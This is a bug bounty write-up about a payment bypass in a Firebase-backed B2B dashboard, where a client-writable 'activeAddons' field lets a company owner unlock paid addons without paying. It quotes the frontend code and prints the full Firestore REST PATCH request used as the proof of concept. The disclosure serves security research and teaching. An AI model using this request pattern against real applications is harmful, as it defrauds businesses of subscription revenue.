> *In the name of Allah, the Most Gracious, the Most Merciful.*

First, I would like to declare that because of the security policy of the program, I will keep the target name and project identifiers redacted. During testing a B2B business dashboard, I noticed the application was built on **Firebase**, using **Firestore** and **Cloud Functions** on the backend.

While exploring how paid features and subscription addons worked inside the dashboard, I decided to read through the frontend JavaScript bundles instead of just clicking buttons in the UI. That decision led straight to a **Business Logic and Payment Bypass**.

## Reading the Frontend Code

When a company owner sets up their account, the dashboard runs a setup stepper. Inside `/js/addons.js`, I noticed a security comment (`RUL-01`) claiming that `activeAddons` is now written only by the backend Cloud Function `updateBusinessConfig`, which checks whether an addon is paid, in trial, or free:

```javascript
// RUL-01: activeAddons is written only by the server
// (updateBusinessConfig checks newly added addons for subscription/free status).
async _syncAndRender() {
  ...
  body: JSON.stringify({ activeAddons: gewuenscht }),
  ...
}
```

And right below it, the entitlement check `isActive(addonId)` simply trusted whatever was inside that `activeAddons` array on the company document:

```javascript
isActive(addonId) {
  return (
    this._activeAddons.indexOf(addonId) !== -1 ||
    this._grandfatheredAddons.indexOf(addonId) !== -1
  );
}
```

Frontend modules and navigation menus gated paid features (such as `tableReservations`, `tableReservationsPro` at `49.99 €/month`, `floorPlan`, `kitchenOrders`, and `events`) directly on `Addons.isActive(...)`.

Normally, that would be fine if `activeAddons` were truly locked down on the server. However, when I inspected the setup module in `/js/firmeneinrichtung-logic.js`, I spotted `activeAddons` sitting right inside the client side writable field allowlist (`FELDER`):

```javascript
var FELDER = [
  "rechtsform",
  "branche", "brancheDetail", "businessType", "activeAddons",
  "name", "anzeigename", "managingDirector", "street", "postalCode", "city", "bundesland",
];
```

And in `/js/firmeneinrichtung.js`, the generic `speichern(patch)` helper only checked whether the keys existed in `FELDER` before calling Firestore directly from the browser:

```javascript
async speichern(patch) {
  var fremd = Object.keys(patch).filter((k) => Firmeneinrichtung.FELDER.indexOf(k) === -1);
  if (fremd.length) throw new Error("Field not allowed: " + fremd.join(", "));
  await db.collection("companies").doc(this._cid()).update(patch);
}
```

That meant the setup module was contradicting the `RUL-01` comment. If Firestore security rules still allowed the company owner to write `activeAddons`, an attacker could skip Stripe checkout and `updateBusinessConfig` completely.

## Proof of Concept (Verification)

To verify this cleanly without touching any other user's data, I used my own test company account and picked a paid addon that was not active (`tableReservations`, priced at `4.99 €/month`) and had no subscription record.

Instead of going through the billing flow, I took the owner's Firebase ID token and sent a direct Firestore REST `PATCH` request (the exact same call the Firebase client SDK makes):

```http
PATCH https://firestore.googleapis.com/v1/projects/redacted/databases/(default)/documents/companies/<COMPANY_ID>?updateMask.fieldPaths=activeAddons
Authorization: Bearer <REDACTED_OWNER_FIREBASE_ID_TOKEN>
Content-Type: application/json

{
  "fields": {
    "activeAddons": {
      "arrayValue": {
        "values": [
          {"stringValue": "events"},
          {"stringValue": "floorPlan"},
          {"stringValue": "tableReservations"}
        ]
      }
    }
  }
}
```

What came back was `HTTP 200` with `tableReservations` now added to `activeAddons`:

* An immediate `GET` on `companies/<COMPANY_ID>` confirmed `tableReservations` was stored as active.
* Checking `GET .../addonSubscriptions/tableReservations` returned `HTTP 404 NOT_FOUND`, proving no Stripe subscription or payment document existed.
* After verifying the behavior, I restored `activeAddons` back to its original state cleanly.


## Impact

* **Payment and subscription bypass:** Any authenticated company owner can self enable any paid addon from the catalog without paying.
* **Server validation bypass:** Writing directly to Firestore skips `updateBusinessConfig` and all server side billing checks.
* **Immediate feature unlock:** Both frontend feature gates and matching server side gates trust `companies/{companyId}.activeAddons` as the source of entitlement truth.


## The Takeaway

**Never trust developer comments about what is "server only" without testing it yourself.** Applications evolve fast, and old helper functions or overly permissive Firestore rules often leave side doors open long after a security patch was supposedly added. Reading the JavaScript carefully is one of the fastest ways to spot these gaps.

***

*By Rαqιη Αλ Αѕʀααʀ*
